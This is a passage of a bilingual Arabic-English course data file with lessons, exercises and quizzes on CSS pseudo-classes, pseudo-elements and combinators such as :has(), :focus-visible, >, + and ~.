      {
        title: {
          ar: "تنسيق لوحة نموذج ذكية باستخدام `:has()` و`:focus-visible`",
          en: "Style a reactive form panel using `:has()` and `:focus-visible`",
        },
        prompt: {
          ar: "اكتب CSS تغيّر حدود `.panel` إلى الأزرق عند التركيز على أي حقل داخلها (`.panel:focus-within`)، وتبرز زر `.primary:focus-visible` بحلقة واضحة، وتخصّص `::selection`.",
          en: "Write CSS highlighting `.panel` when any child input has focus (`:focus-within`), giving `.primary:focus-visible` a clear outline, and styling `::selection`.",
        },
        hint: {
          ar: "تعمل `:focus-within` و`:has(input:focus)` لتنسيق الحاوية الأب لحظة التركيز على الحقل.",
          en: "Both `:focus-within` and `:has(input:focus)` style the parent container while an input is focused.",
        },
        solution: {
          language: "CSS",
          code: ".panel {\n  border: 2px solid #cbd5e1;\n  border-radius: 10px;\n  padding: 1rem;\n  transition: border-color 150ms ease;\n}\n.panel:has(input:focus) {\n  border-color: #2563eb;\n  background: #eef4ff;\n}\n.primary:focus-visible {\n  outline: 3px solid #2563eb;\n  outline-offset: 3px;\n}\n::selection {\n  background: #dbeafe;\n  color: #0f172a;\n}",
          explanation: {
            ar: "يتفاعل الصندوق الأب مع تركيز الحقل بـCSS خالصة مع حلقة تركيز واضحة للوحة المفاتيح.",
            en: "The parent panel responds to child focus in pure CSS while keeping keyboard focus rings crisp.",
          },
        },
      },
    ],
    takeawaysAr: [
      "`:` للفئات الزائفة (حالات/مواقع) و`::` للعناصر الزائفة (أجزاء مولّدة).",
      "`:focus-visible` و`:user-invalid` و`:has()` تمنحك واجهات تفاعلية متاحة بـCSS خالصة.",
      "لا تضع معلومات جوهرية في `::before`/`::after` لأنها غير قابلة للتحديد ولا تنتمي لـDOM النصي.",
    ],
    takeawaysEn: [
      "Use `:` for pseudo-classes (state/structure) and `::` for pseudo-elements (generated parts).",
      "`:focus-visible`, `:user-invalid`, and `:has()` unlock accessible interactive UI in pure CSS.",
      "Never place essential content inside `::before`/`::after`.",
    ],
    code: 'a:hover { color: #1d4ed8; }\nbutton:focus-visible { outline: 3px solid #2563eb; outline-offset: 2px; }\n.panel { border: 2px solid #cbd5e1; border-radius: 10px; padding: 1rem; }\n.panel:has(input:focus) { border-color: #2563eb; background: #eef4ff; }\n.badge::before { content: "★ " / ""; color: #f59e0b; }\n::selection { background: #dbeafe; color: #0f172a; }',
    quiz: [
      {
        questionAr:
          "ما الميزة الكبرى للفئة الزائفة `:focus-visible` مقارنة بـ`:focus` التقليدية؟",
        questionEn:
          "What is the main benefit of `:focus-visible` over `:focus`?",
        optionsAr: [
          "تحذف حلقة التركيز تمامًا عن الجميع",
          "تُظهر حلقة التركيز الواضحة لمستخدمي لوحة المفاتيح وتُخفيها عن نقرات الفأرة العابرة على الأزرار",
          "تعمل في الوضع الداكن فقط",
          "لا تعمل مع الروابط",
        ],
        optionsEn: [
          "Removes focus outlines for all users",
          "Displays visible focus indicators for keyboard navigation while avoiding intrusive outlines on mouse clicks",
          "Works in dark mode only",
          "Does not work on links",
        ],
        answer: 1,
        explanationAr:
          "توازن `:focus-visible` بين الجمال البصري لنقرات الفأرة والإتاحة الصارمة لمستخدمي لوحة المفاتيح.",
        explanationEn:
          "`:focus-visible` keeps keyboard navigation accessible while avoiding visual clutter during mouse clicks.",
      },
      {
        questionAr: "ماذا يفعل المحدد `.card:has(img)` في CSS الحديثة؟",
        questionEn: "What does `.card:has(img)` match in modern CSS?",
        optionsAr: [
          "يستهدف كل `<img>` داخل `.card`",
          "يستهدف عنصر `.card` نفسه **بشرط** أن يحتوي بداخله على عنصر `<img>`",
          "يحذف الصور من البطاقة",
          "يستهدف البطاقات التي لا تحتوي صورًا",
        ],
        optionsEn: [
          "Matches every `<img>` inside `.card`",
          "Matches the `.card` element itself **only if** it contains an `<img>` descendant",
          "Removes images from `.card`",
          "Matches cards without images",
        ],
        answer: 1,
        explanationAr:
          "`:has()` يفحص وجود أو حالة عناصر داخلية لتنسيق العنصر الحاوي نفسه.",
        explanationEn:
          "`:has()` checks descendant presence/state and styles the matched parent container itself.",
      },
      {
        questionAr:
          "لماذا يتفوق `:user-invalid` على `:invalid` لتنسيق حقول النماذج؟",
        questionEn:
          "Why is `:user-invalid` better UX than `:invalid` for form fields?",
        optionsAr: [
          "لأن `:invalid` يلوّن كل الحقول الإلزامية بالأحمر فور فتح الصفحة قبل أن يكتب المستخدم حرفًا واحدًا، بينما `:user-invalid` ينتظر تفاعل المستخدم",
          "لأن `:invalid` لا يعمل مع `required`",
          "لأن `:user-invalid` يتحقق على الخادم تلقائيًا",
          "لا يوجد فرق بينهما",
        ],
        optionsEn: [
          "`:invalid` flags empty required inputs red immediately on page load, whereas `:user-invalid` waits until after user interaction",
          "`:invalid` ignores `required`",
          "`:user-invalid` runs server-side validation",
          "There is no difference",
        ],
        answer: 0,
        explanationAr:
          "`:user-invalid` يمنع إحباط المستخدم برسائل خطأ حمراء قبل أن يبدأ بالكتابة أصلًا.",
        explanationEn:
          "`:user-invalid` avoids alarming red borders before the user has even interacted with the field.",
      },
      {
        questionAr:
          'لماذا لا يظهر `img::before { content: "جديد"; }` على عنصر `<img>`؟',
        questionEn:
          'Why does `img::before { content: "New"; }` never render on an `<img>` element?',
        optionsAr: [
          "لأن الصور لا تدعم اللغة العربية",
          "لأن `<img>` عنصر فارغ/مُستبدَل (`Replaced Void Element`) لا يملك محتوى داخليًا ليُولّد بداخله `::before` أو `::after`",
          "لأن `::before` يعمل مع `div` فقط",
          "لأن `content` تتطلب `display: grid`",
        ],
        optionsEn: [
          "Images do not support text",
          "`<img>` is a replaced void element with no internal content box to host `::before` or `::after`",
          "`::before` only works on `div`",
          "`content` requires `display: grid`",
        ],
        answer: 1,
        explanationAr:
          "العناصر الزائفة `::before` و`::after` تُحقن كأبناء افتراضيين داخل العنصر، وهو غير ممكن للعناصر الفارغة مثل `<img>` و`<input>`.",
        explanationEn:
          "`::before`/`::after` generate child boxes inside an element, which void replaced elements (`<img>`, `<input>`) cannot hold.",
      },
    ],
  },
  {
    slug: "combinators",
    titleAr:
      "الروابط التركيبية (`Combinators`) وآلية مطابقة المتصفح من اليمين لليسار",
    titleEn: "CSS Combinators and right-to-left browser selector matching",
    summaryAr:
      "استهداف العلاقات الهيكلية في شجرة DOM بدقة: روابط النسل (` `)، والابن المباشر (`>`)، والأخ المجاور (`+`)، والأخوة اللاحقة (`~`)، وفهم لماذا تقرأ محركات المتصفح المحددات من اليمين إلى اليسار وتجنب السلاسل الهشة.",
    summaryEn:
      "Target exact DOM relationships with descendant (` `), direct child (`>`), next-sibling (`+`), and subsequent-sibling (`~`) combinators, understand why browsers match right-to-left, and avoid brittle deep selector chains.",
    duration: "60 دقيقة",
    source:
      "https://developer.mozilla.org/en-US/docs/Learn_web_development/Core/Styling_basics/Combinators",
    prerequisitesAr: [
      "فهم شجرة DOM (الأب، الابن، النسل، والأشقاء) ومحددات CSS.",
    ],
    prerequisitesEn: [
      "Understanding of DOM relationships (parent, child, descendant, siblings) and CSS selectors.",
    ],
    objectivesAr: [
      "التمييز الدقيق بين الروابط التركيبية الأربعة: المسافة (` `)، `>`، `+`، و`~`.",
      "استثمار النمط المعماري الشهير **Lobotomized Owl (`* + *`)** لإضافة تباعد عمودي متسق بين العناصر المتتالية دون هامش زائد للأول أو الأخير.",
      "فهم كيف يقيّم محرك المتصفح المحددات **من اليمين إلى اليسار** (بدءًا من `Key Selector`) وتجنب السلاسل العميقة المرتبطة بهيكل HTML.",
      "معرفة أن الروابط التركيبية بحد ذاتها (`>`, `+`, `~`, المسافة) تضيف **`(0, 0, 0)`** إلى الأولوية (`Specificity`).",
    ],
    objectivesEn: [
      "Distinguish all four combinators: descendant (` `), direct child (`>`), next-sibling (`+`), and subsequent-sibling (`~`).",
      "Apply the **stack spacing pattern (`> * + *`)** for consistent vertical rhythm without stray top/bottom margins.",
      "Explain why browser engines evaluate selectors **right-to-left** starting at the `Key Selector`, and why flat classes beat deep chains.",
      "Confirm that combinators themselves contribute **`(0, 0, 0)`** to specificity.",
    ],
    explanationAr: [],
    explanationEn: [],
    sections: [
      {
        title: {
          ar: "الروابط التركيبية الأربعة وكيف يطابقها المحرك من اليمين لليسار",
          en: "The four combinators and right-to-left selector evaluation",
        },
        paragraphs: {
          ar: [
            "تربط **الروابط التركيبية (`Combinators`)** بين محددين أو أكثر لوصف علاقتهما في شجرة DOM، ولا تضيف أي وزن إضافي لـ`Specificity` وحدها. على سبيل المثال، في قاعدة `.stack > * + * { margin-block-start: 1rem; }`، يضيف المتصفح هامشًا علويًا لكل ابن مباشر يسبقه أخ آخر، فيحصل العمود كله على تباعد منتظم دون أي هامش زائد فوق العنصر الأول!",
            "معلومة هندسية مهمة عن محركات المتصفحات (`Blink`, `Gecko`, `WebKit`): يقرأ المتصفح المحدد **من اليمين إلى اليسار** بدءًا من المحدد الأيمن (**`Key Selector`**)! ففي `.sidebar ul li a` يفحص المتصفح أولًا **جميع عناصر `<a>` في الصفحة** ثم يصعد في الشجرة ليتحقق إن كان لها أب `li` ثم `ul` ثم `.sidebar`. لهذا فإن كتابة فئة واضحة `.sidebar-link` أبسط وأسرع وأكثر صمودًا أمام تعديلات HTML من سلسلة عميقة من 5 مستويات.",
          ],
          en: [
            "**Combinators** connect selectors via DOM relationships while contributing **zero specificity** themselves. A favorite layout pattern—`.stack > * + * { margin-block-start: 1rem; }`—spaces every direct child that follows a sibling without adding extra margin above the first child.",
            "Browser engines (`Blink`, `Gecko`, `WebKit`) evaluate selectors **right-to-left**, starting from the rightmost **`Key Selector`**: for `.sidebar ul li a`, the engine checks every `<a>` on the page and walks upward. A clean class like `.sidebar-link` is faster and decoupled from HTML refactoring.",
          ],
        },
        table: {
          title: {
            ar: "مرجع الروابط التركيبية الأربعة في CSS",
            en: "Reference of all four CSS combinators",
          },
          headers: {
            ar: ["الرابط", "الاسم", "ما الذي يطابقه؟"],
            en: ["Combinator", "Name", "What it matches"],
          },
          rows: [
            {
              cellsAr: [
                "`A B` (مسافة)",
                "النسل (`Descendant`)",
                "أي `B` داخل `A` على أي عمق كان.",
              ],
              cellsEn: [
                "`A B` (space)",
                "Descendant",
                "Any `B` inside `A` at any nesting depth.",
              ],
            },
            {
              cellsAr: [
                "`A > B`",
                "الابن المباشر (`Child`)",
                "`B` الذي يكون ابنه المباشر `A` فقط (عمق 1).",
              ],
              cellsEn: [
                "`A > B`",
                "Direct child",
                "`B` whose immediate parent is `A` (depth 1).",
              ],
            },
            {
              cellsAr: [
                "`A + B`",
                "الأخ التالي مباشرة (`Next-sibling`)",
                "`B` الذي يأتي فورًا بعد `A` ولهما نفس الأب.",
              ],
              cellsEn: [
                "`A + B`",
                "Next-sibling",
                "`B` immediately following `A` under the same parent.",
              ],
            },
            {
              cellsAr: [
                "`A ~ B`",
                "الأخوة اللاحقة (`Subsequent-sibling`)",
                "كل `B` يأتي بعد `A` (مباشرة أو غير مباشرة) بنفس الأب.",
              ],
              cellsEn: [
                "`A ~ B`",
                "Subsequent-sibling",
                "Every `B` appearing after `A` under the same parent.",
              ],
            },
          ],
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "ربط CSS بسلاسل DOM عميقة وهشة مثل main > section > div > ul > li > a",
          en: "Coupling CSS to brittle deep DOM chains like main > section > div > ul > li > a",
        },
        body: {
          ar: 'أي تغيير بسيط في بنية HTML (كإضافة `<div class="wrapper">`) يكسر السلسلة فورًا ويضخّم `Specificity`. التزم بمحددات قصيرة بعمق 1–2 مستويات.',
          en: "Adding one wrapper `<div>` breaks deep combinator chains and bloats specificity. Keep selectors shallow (1–2 levels) with clear classes.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تطبيق الروابط `>` و`+` و`~` على شريط تنقل ومقال",
          en: "Apply `>`, `+`, and `~` combinators to a nav and article",
        },
        prompt: {
          ar: "اكتب قواعد CSS تجعل `nav > ul` صفًا مرنًا (`display: flex; gap: 1rem; list-style: none;`), وتضيف تمييزًا للفقرة الأولى فقط بعد `h2` (`h2 + p`), وتميّز جميع عناصر `.card` اللاحقة بعد `.featured`.",
          en: "Write CSS turning `nav > ul` into a flex row, styling only the paragraph immediately after `h2` (`h2 + p`), and tinting `.card` siblings following `.featured`.",
        },
        hint: {
          ar: "استخدم `nav > ul` للابن المباشر، و`h2 + p` للفقرة المجاورة مباشرةً فقط.",
          en: "Use `nav > ul` for the direct child list and `h2 + p` for the immediately adjacent lead paragraph.",
        },
        solution: {
          language: "CSS",
          code: "nav > ul {\n  display: flex;\n  gap: 1rem;\n  list-style: none;\n  padding: 0;\n  margin: 0;\n}\nh2 + p {\n  font-size: 1.05rem;\n  color: #1e293b;\n  border-inline-start: 3px solid #2563eb;\n  padding-inline-start: 0.75rem;\n}\n.card.featured ~ .card {\n  opacity: 0.88;\n}",
          explanation: {
            ar: "يمنع `nav > ul` تسرّب التنسيق للقوائم الفرعية المتداخلة، ويخصّ `h2 + p` الفقرة التمهيدية التالية للعنوان فقط.",
            en: "`nav > ul` avoids leaking flex styles to nested sub-lists, and `h2 + p` targets only the opening paragraph after `h2`.",
          },
        },
      },
    ],
    takeawaysAr: [
      "المسافة للنسل، `>` للابن المباشر، `+` للأخ التالي مباشرةً، و`~` لكل الأخوة اللاحقين.",
      "الروابط التركيبية لا تزيد الأولوية (`Specificity`)، لكن المحددات المضافة حولها تزيدها.",
      "محركات المتصفح تطابق المحددات من اليمين لليسار؛ حافظ على محددات قصيرة ومسطّحة.",
    ],
    takeawaysEn: [
      "Space = descendant, `>` = direct child, `+` = immediate next sibling, `~` = all subsequent siblings.",
      "Combinators themselves add zero specificity; the selectors they connect add weight.",
      "Browsers match right-to-left—keep selectors short and class-based.",
    ],
    code: "nav > ul {\n  display: flex;\n  gap: 1rem;\n  list-style: none;\n  padding: 0;\n  margin: 0;\n}\nh2 + p {\n  color: #1d4ed8;\n  font-weight: 600;\n}\n.card:is(.featured, .active) {\n  border: 2px solid #2563eb;\n  border-radius: 10px;\n  padding: 1rem;\n}",
    quiz: [
      {
        questionAr: "ما الفرق الدقيق بين `h2 + p` و`h2 ~ p`؟",
        questionEn:
          "What is the exact difference between `h2 + p` and `h2 ~ p`?",
        optionsAr: [
          "لا يوجد فرق بينهما",
          "`h2 + p` يطابق فقط الفقرة التي تلي `h2` **مباشرةً**، بينما `h2 ~ p` يطابق **كل** الفقرات اللاحقة لـ`h2` ضمن نفس الأب",
          "`h2 + p` يطابق فقرة داخل `h2`",
          "`h2 ~ p` يطابق الفقرات السابقة لـ`h2`",
        ],
        optionsEn: [
          "No difference",
          "`h2 + p` matches only the `<p>` **immediately** following `h2`, whereas `h2 ~ p` matches **all** subsequent `<p>` siblings under the same parent",
          "`h2 + p` matches `<p>` nested inside `h2`",
          "`h2 ~ p` matches `<p>` elements preceding `h2`",
        ],
        answer: 1,
        explanationAr:
          "`+` للأخ المجاور الفوري فقط، و`~` لجميع الأشقاء اللاحقين في نفس المستوى.",
        explanationEn:
          "`+` selects the immediate next sibling only, whereas `~` selects every following sibling.",
      },
      {
        questionAr:
          "ما مقدار ما يضيفه الرابط `>` نفسه إلى وزن الأولوية (`Specificity`) في `ul > li` مقارنة بـ`ul li`؟",
        questionEn:
          "How much specificity does the `>` combinator itself add to `ul > li` compared to `ul li`?",
        optionsAr: [
          "يضيف `(0, 1, 0)`",
          "يضيف `(0, 0, 1)`",
          "لا يضيف شيئًا `(0, 0, 0)`؛ كلاهما له نفس الوزن `(0, 0, 2)`",
          "يضيف `(1, 0, 0)`",
        ],
        optionsEn: [
          "Adds `(0, 1, 0)`",
          "Adds `(0, 0, 1)`",
          "Adds zero `(0, 0, 0)`—both have identical specificity `(0, 0, 2)`",
          "Adds `(1, 0, 0)`",
        ],
        answer: 2,
        explanationAr:
          "الروابط التركيبية (` `, `>`, `+`, `~`) ذات وزن صفر في خوارزمية Specificity.",
        explanationEn:
          "Combinators contribute zero weight to specificity calculation.",
      },
      {
        questionAr:
          "بأي اتجاه تقرأ محركات المتصفح المحدد `.nav ul li a` عند مطابقة العناصر؟",
        questionEn:
          "In which direction do browser engines evaluate `.nav ul li a` when matching DOM elements?",
        optionsAr: [
          "من اليسار إلى اليمين بدءًا من `.nav`",
          "من اليمين إلى اليسار بدءًا من المحدد المفتاحي (`Key Selector`) وهو `a`",
          "من المنتصف نحو الأطراف",
          "عشوائيًا حسب حجم الملف",
        ],
        optionsEn: [
          "Left-to-right starting at `.nav`",
          "Right-to-left starting at the rightmost `Key Selector` (`a`)",
          "From the middle outward",
          "Randomly based on stylesheet size",
        ],
        answer: 1,
        explanationAr:
          "تبدأ المطابقة من أقصى اليمين (`a`) ثم تصعد عبر الآباء، مما يقلّل سريعًا عدد العناصر غير المطابقة.",
        explanationEn:
          "Matching starts at the rightmost key selector (`a`) and checks ancestors upward to reject non-matches fast.",
      },
      {
        questionAr:
          "ماذا يحقق النمط `.stack > * + * { margin-block-start: 1rem; }`؟",
        questionEn:
          "What does `.stack > * + * { margin-block-start: 1rem; }` accomplish?",
        optionsAr: [
          "يضيف هامشًا علويًا لكل عنصر في الصفحة كلها",
          "يضيف تباعدًا عموديًا منتظمًا بين الأبناء المباشرين لـ`.stack` فقط دون إضافة هامش فوق الابن الأول",
          "يحذف الهامش بين جميع العناصر",
          "يعكس ترتيب العناصر عموديًا",
        ],
        optionsEn: [
          "Adds top margin to every element on the page",
          "Applies uniform vertical spacing between direct children of `.stack` without adding margin above the first child",
          "Removes all margins",
          "Reverses vertical element order",
        ],
        answer: 1,
        explanationAr:
          "الابن الأول ليس له أخ سابق فلا يطابق `* + *`، بينما كل ابن تالٍ يأخذ هامشًا علويًا منتظمًا.",
        explanationEn:
          "The first child has no preceding sibling so it gets zero top margin, while every subsequent sibling gets uniform spacing.",
      },
    ],
  },
];
